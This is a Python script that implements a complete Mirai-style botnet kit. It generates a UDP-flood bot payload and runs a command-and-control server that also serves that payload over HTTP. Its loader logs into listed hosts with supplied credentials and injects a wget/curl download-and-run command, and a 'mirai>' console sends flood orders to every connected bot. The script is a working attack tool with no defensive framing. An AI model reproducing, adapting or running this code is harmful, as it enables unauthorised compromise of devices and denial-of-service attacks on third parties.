#!/usr/bin/env python3
import socket, threading, time, os, base64, random, string
from http.server import HTTPServer, SimpleHTTPRequestHandler

PORT = 30033

# ==========================================
# 1. THE BOT CODE (Generated dynamically)
# ==========================================
bot_code = """
import socket, threading, time, random, os
C2_IP = "127.0.0.1"
C2_PORT = 30033
def attack(target, port, dur):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    end = time.time() + dur
    while time.time() < end:
        s.sendto(os.urandom(1024), (target, port))
while True:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((C2_IP, C2_PORT))
        s.send(b"HELLO_BOT")
        while True:
            cmd = s.recv(1024).decode()
            if not cmd: break
            if cmd.startswith("ATTACK"):
                _, t, p, d = cmd.split()
                threading.Thread(target=attack, args=(t, int(p), int(d))).start()
    except:
        time.sleep(5)
"""

with open("bot_payload.py", "w") as f:
    f.write(bot_code)

# ==========================================
# 2. C2 SERVER & HTTP SERVER
# ==========================================
bots = []

def handle_bot(conn):
    bots.append(conn)
    print(f"\n\033[92m[+] New Bot Connected! Total: {len(bots)}\033[0m")
    print("mirai> ", end="", flush=True)
    try:
        while True:
            data = conn.recv(1024)
            if not data: break
    except:
        pass
    bots.remove(conn)
    print(f"\n\033[91m[-] Bot Disconnected. Total: {len(bots)}\033[0m")
    print("mirai> ", end="", flush=True)

def bot_server():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(("0.0.0.0", PORT))
    s.listen(100)
    while True:
        conn, addr = s.accept()
        # Check if it's an HTTP request or a Bot
        conn.settimeout(2)
        try:
            data = conn.recv(1024)
            if b"GET" in data:
                # It's HTTP -> serve bot_payload.py
                conn.send(b"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\n\r\n")
                with open("bot_payload.py", "rb") as f:
                    conn.send(f.read())
                conn.close()
            elif b"HELLO_BOT" in data:
                # It's a bot
                conn.settimeout(None)
                threading.Thread(target=handle_bot, args=(conn,), daemon=True).start()
        except:
            conn.close()

# ==========================================
# 3. INFECTOR (Loader)
# ==========================================
def infect(ip, port, user, pw):
    try:
        s = socket.create_connection((ip, port), timeout=5)
        s.settimeout(3)
        try: banner = s.recv(1024).decode('utf-8', 'ignore').lower()
        except: banner = ""

        if "login" in banner or "user" in banner:
            s.sendall(f"{user}\n".encode())
            time.sleep(0.5)
            s.recv(1024)
        
        if pw:
            s.sendall(f"{pw}\n".encode())
            time.sleep(0.5)
            resp = s.recv(1024).decode('utf-8', 'ignore').lower()
            if "incorrect" in resp or "failed" in resp:
                s.close()
                return

        # Inject command
        cmd = "cd /tmp && wget -q http://127.0.0.1:30033/bot_payload.py -O b.py || curl -s http://127.0.0.1:30033/bot_payload.py -o b.py; python3 b.py &\n"
        s.sendall(cmd.encode())
        time.sleep(1)
        s.close()
        print(f"\033[92m[INJECTED] {ip}:{port}\033[0m")
    except Exception as e:
        pass

def loader():
    print("\033[96m[*] Starting Loader...\033[0m")
    # Read targets
    targets = []
    if not os.path.exists("list_target.txt"):
        print("\033[91m[-] list_target.txt not found!\033[0m")
        return
    with open("list_target.txt", "r") as f:
        for line in f:
            if line.strip(): targets.append(line.strip())
    
    print(f"[*] Loaded {len(targets)} targets. Infecting...")
    
    # Simple threading
    def worker(targets):
        for t in targets:
            parts = t.split(":")
            if len(parts) >= 2:
                ip = parts[0]
                port = int(parts[1])
                user = parts[2] if len(parts) > 2 else ""
                pw = parts[3] if len(parts) > 3 else ""
                infect(ip, port, user, pw)

    threads = []
    for _ in range(50):
        th = threading.Thread(target=worker, args=(targets,))
        th.start()
        threads.append(th)
    for th in threads: th.join()
    print("\033[92m[*] Infection cycle complete.\033[0m")

# ==========================================
# 4. COMMAND LINE INTERFACE
# ==========================================
def cli():
    time.sleep(1)
    print("\033[35m=== LOCAL C2 (Port 30033) ===\033[0m")
    print("Type 'help' for commands.")
    while True:
        cmd = input("mirai> ").strip()
        if cmd == "help":
            print("  load    - Start infection")
            print("  bots    - Show connected bots")
            print("  attack  - Send attack to all bots")
            print("  exit    - Quit")
        elif cmd == "load":
            threading.Thread(target=loader, daemon=True).start()
        elif cmd == "bots":
            print(f"Connected Bots: {len(bots)}")
        elif cmd == "attack":
            if not bots:
                print("No bots connected.")
                continue
            target = input("Target IP: ")
            port = input("Target Port: ")
            dur = input("Duration (sec): ")
            for b in bots:
                try: b.sendall(f"ATTACK {target} {port} {dur}".encode())
                except: pass
            print("\033[92m[+] Attack sent!\033[0m")
        elif cmd == "exit":
            break

if __name__ == "__main__":
    # Start servers in background
    threading.Thread(target=bot_server, daemon=True).start()
    # Start CLI
    cli()